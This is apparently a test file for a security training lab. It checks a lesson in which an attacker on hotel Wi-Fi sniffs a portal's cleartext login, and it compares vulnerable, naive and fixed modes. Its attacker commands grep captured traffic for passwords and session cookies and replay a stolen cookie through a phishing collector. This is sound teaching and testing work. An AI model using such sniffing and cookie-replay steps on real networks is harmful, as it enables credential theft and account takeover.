import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, a02Base, closeTraceCursors, demoFences, getPage, inAttacker, postForm, presenterApi, resetA02Portal, traceCursor } from "./helpers.ts";

// cleartext-login: Erik signs in to the portal over the hotel Wi-Fi (the attacker's proxy, attacker/wifi.py)
// at http://portal.nordvik.example. Vulnerable is plain HTTP end to end; Naive posts only the sign-in form to
// HTTPS and keeps a cookie without Secure; Fixed answers plain HTTP with a redirect (or a refusal) before
// reading it, sends HSTS and sets a Secure cookie. The attacker reads /tmp/wifi/capture.log.

const ID = "cleartext-login";
const LESSON = "A02/cleartext-transport/hotel-wifi.md";
type Mode = "vulnerable" | "naive" | "fixed";
const PASSWORD = "lingonberry-2021"; // secret-scan:allow
const SESSION = "nordvik_portal_session";
const WIFI = "http://portal.nordvik.example";

const GREP = "grep -a -B13 'secret=' /tmp/wifi/capture.log";
const CLEAR = ": > /tmp/wifi/capture.log";
const NAIVE_COUNT = "grep -a -c 'secret=' /tmp/wifi/capture.log";
const COOKIE_GREP = "grep -a -o 'nordvik_portal_session=[^;[:space:]]*' /tmp/wifi/capture.log | tail -1";
const COUNT = "grep -a -c 'secret=\\|nordvik_portal_session=' /tmp/wifi/capture.log; grep -a -m1 -A2 'CONNECT, encrypted' /tmp/wifi/capture.log";

beforeEach(resetA02Portal);
afterEach(() => closeTraceCursors());

/** Has the victim bot run the lesson's n-th victim-bot fence, as Erik on the Wi-Fi, for `mode`. */
async function erikRuns(mode: Mode, index: number): Promise<{ ok: boolean; log: string[]; text: string }> {
  const r = await presenterApi("/api/victim/run", { variant: ID, mode, step: 2, index });
  assert.equal(r.status, 200, r.text);
  return { ...(JSON.parse(r.text) as { ok: boolean; log: string[] }), text: r.text };
}
const capture = async (): Promise<string> => (await inAttacker(["cat /tmp/wifi/capture.log"])).stdout;
const attacker = async (line: string) => {
  const r = await inAttacker([line]);
  return { code: r.code, out: r.stdout.trim(), err: r.stderr.trim() };
};
/** The Victim pane's side: the mode's own address through the gateway. */
const via = (mode: Mode, path: string) => `${a02Base(ID, mode)}${path}`;

test("the lesson's fences are the ones these tests replay", async () => {
  assert.deepEqual(await demoFences(LESSON, "victim-bot"), ["erik-signs-in-on-wifi", "erik-signs-in-on-wifi", "erik-signs-in-on-wifi"]);
  assert.deepEqual(await demoFences(LESSON, "attacker-terminal"), [GREP, CLEAR, `${NAIVE_COUNT}; ${COOKIE_GREP} | /opt/tools/use-cookie.py cleartext-login/naive`, CLEAR, COUNT]);
  assert.deepEqual(await demoFences(LESSON, "victim"), ["erik.lund", PASSWORD]);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), [`phish/use-cookie-${ID}`]);
});

test("vulnerable: Erik's plain POST crosses the Wi-Fi with his password, and the password signs the attacker in", async () => {
  const trace = await traceCursor(ID, "portal", "vulnerable");
  const run = await erikRuns("vulnerable", 0);
  assert.equal(run.ok, true, run.text);
  const g = await attacker(GREP);
  assert.equal(g.code, 0, g.err);
  assert.match(g.out, new RegExp(`POST http://portal\\.nordvik\\.example/v/${ID}/vulnerable/login HTTP/1\\.1`), "the whole request is in view");
  assert.match(g.out, new RegExp(`customer=erik\\.lund&secret=${PASSWORD}`));
  // The attacker's own browser (the Victim pane): the sniffed password opens Erik's Overview.
  const cookie = (await postForm(via("vulnerable", "login"), { customer: "erik.lund", secret: PASSWORD })).setCookies[0]!.split(";")[0]!;
  assert.match((await getPage(via("vulnerable", "overview"), cookie)).text, /Welcome back, Erik/);
  await trace.next((e) => e["kind"] === "note" && e["detail"] === "sign-in over plain HTTP from 10.68.0.20");
});

test("naive: the form went over HTTPS, so the password grep finds nothing; the cookie is in the capture and opens Erik's Overview", async () => {
  const run = await erikRuns("naive", 1);
  assert.equal(run.ok, true, run.text);
  assert.doesNotMatch(await capture(), new RegExp(PASSWORD));
  // The attacker counts the password lines (none), then takes the cookie from the capture, as the lesson's fence does.
  const c = await attacker(`${NAIVE_COUNT}; ${COOKIE_GREP} | /opt/tools/use-cookie.py cleartext-login/naive`);
  assert.equal(c.code, 0, c.err);
  assert.equal(c.out.split("\n")[0], "0");
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie-${ID}/naive`, { redirect: "manual" });
  assert.equal(page.status, 303);
  const set = page.headers.getSetCookie()[0]!;
  assert.match(set, new RegExp(`^${SESSION}=[0-9a-f]{64}; Path=/v/${ID}/naive/; HttpOnly; SameSite=Lax$`));
  assert.equal(page.headers.get("location"), `${ORIGINS.portal}/v/${ID}/naive/overview`);
  const overview = await getPage(page.headers.get("location")!, set.split(";")[0]!);
  assert.equal(overview.status, 200);
  assert.match(overview.text, /Welcome back, Erik/);
  assert.match(overview.text, /NV-2021-0187/, "Erik's own invoices");
});

test("naive: a cookie the attacker makes up opens nothing (the value has to come from Erik's capture)", async () => {
  const made = await attacker(`echo ${"0".repeat(64)} | /opt/tools/use-cookie.py cleartext-login/naive`);
  assert.equal(made.code, 0, made.err);
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie-${ID}/naive`, { redirect: "manual" });
  const overview = await fetch(page.headers.get("location")!, { redirect: "manual", headers: { cookie: page.headers.getSetCookie()[0]!.split(";")[0]! } });
  assert.equal(overview.status, 303);
  assert.match(overview.headers.get("location") ?? "", /login$/);
});

test("fixed: the run succeeds and the capture holds no password and no cookie, only a first plain GET and a tunnel", async () => {
  const run = await erikRuns("fixed", 2);
  assert.equal(run.ok, true, run.text);
  const c = await attacker(COUNT);
  const [count, ...rest] = c.out.split("\n");
  assert.equal(count, "0", c.out);
  assert.match(rest.join("\n"), /\(CONNECT, encrypted\)/);
  const cap = await capture();
  assert.doesNotMatch(cap, new RegExp(PASSWORD));
  assert.match(cap, new RegExp(`GET http://portal\\.nordvik\\.example/v/${ID}/fixed/login HTTP/1\\.1`), "the first plain request, before the redirect");
  assert.match(cap, /HTTP\/1\.1 308/);
});

test("fixed: the second plain visit never reaches the Wi-Fi (the browser learned HSTS)", async () => {
  const run = await erikRuns("fixed", 2);
  assert.equal(run.ok, true, run.text);
  assert.ok(run.log.some((l) => l.startsWith("opened invoices")), run.text);
  const cap = await capture();
  assert.doesNotMatch(cap, new RegExp(`/v/${ID}/fixed/invoices`), "no plain request for the invoices page");
});

test("fixed: the cookie grep finds nothing, so use-cookie.py refuses the empty value and the page has nothing", async () => {
  await erikRuns("fixed", 2);
  const c = await attacker(`${COOKIE_GREP} | /opt/tools/use-cookie.py cleartext-login/fixed`);
  assert.notEqual(c.code, 0);
  assert.match(c.err, /Nothing to stash/);
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie-${ID}/fixed`, { redirect: "manual" });
  assert.equal(page.status, 404);
});

test("fixed: an HTTP GET is a 308 to the same path on HTTPS, an HTTP POST is a 403, neither reads a body", async () => {
  const get = await attacker(`curl -s -m 5 -i ${WIFI}/v/${ID}/fixed/invoices?a=1`);
  assert.match(get.out, /^HTTP\/1\.1 308/);
  assert.match(get.out, new RegExp(`\\r?\\nLocation: https://portal\\.nordvik\\.example/v/${ID}/fixed/invoices\\?a=1`, "i"));
  const post = await attacker(`curl -s -m 5 -i -d 'customer=erik.lund&secret=${PASSWORD}' ${WIFI}/v/${ID}/fixed/login`);
  assert.match(post.out, /^HTTP\/1\.1 403/);
  assert.doesNotMatch(post.out, /Set-Cookie|session/i);
  // 40 KiB is past the portal's 16 KiB body limit (a 413 if anything read it): the answer is still the 403.
  const big = await attacker(`head -c 40000 /dev/zero | tr '\\0' a | curl -s -m 5 -o /dev/null -w '%{http_code}' --data-binary @- ${WIFI}/v/${ID}/fixed/login`);
  assert.equal(big.out, "403");
});

test("fixed: HTTPS carries Strict-Transport-Security and a Secure HttpOnly session cookie", async () => {
  const head = await attacker(`curl -sk -m 5 -I https://portal.nordvik.example/v/${ID}/fixed/login`);
  assert.match(head.out, /strict-transport-security: max-age=31536000; includeSubDomains/i);
  const signIn = await attacker(`curl -sk -m 5 -i -d 'customer=erik.lund&secret=${PASSWORD}' https://portal.nordvik.example/v/${ID}/fixed/login`);
  assert.match(signIn.out, /^HTTP\/1\.1 303/);
  assert.match(signIn.out, new RegExp(`set-cookie: ${SESSION}=[0-9a-f]{64}; Path=/v/${ID}/fixed/; HttpOnly; Secure; SameSite=Lax`, "i"));
  assert.match(signIn.out, /location: overview/i);
});

test("vulnerable and naive plain HTTP is never redirected, and they carry no HSTS and no Secure", async () => {
  for (const mode of ["vulnerable", "naive"] as const) {
    const plain = await attacker(`curl -s -m 5 -i ${WIFI}/v/${ID}/${mode}/login`);
    assert.match(plain.out, /^HTTP\/1\.1 200/, mode);
    assert.doesNotMatch(plain.out, /strict-transport-security/i, mode);
    const tls = await attacker(`curl -sk -m 5 -i -d 'customer=erik.lund&secret=${PASSWORD}' https://portal.nordvik.example/v/${ID}/${mode}/login`);
    assert.doesNotMatch(tls.out, /strict-transport-security/i, mode);
    assert.doesNotMatch(tls.out, /set-cookie:[^\r\n]*Secure/i, mode);
  }
});

test("no mode's capture holds a Fixed marker (Strict-Transport-Security, Secure, a 308)", async () => {
  for (const [mode, index] of [["vulnerable", 0], ["naive", 1]] as const) {
    await resetA02Portal();
    const run = await erikRuns(mode, index);
    assert.equal(run.ok, true, run.text);
    const cap = await capture();
    assert.ok(cap.includes(`/v/${ID}/${mode}/`), `${mode}: the capture has Erik's requests`);
    assert.doesNotMatch(cap, /strict-transport-security|;\s*Secure|HTTP\/1\.1 308/i, mode);
  }
});
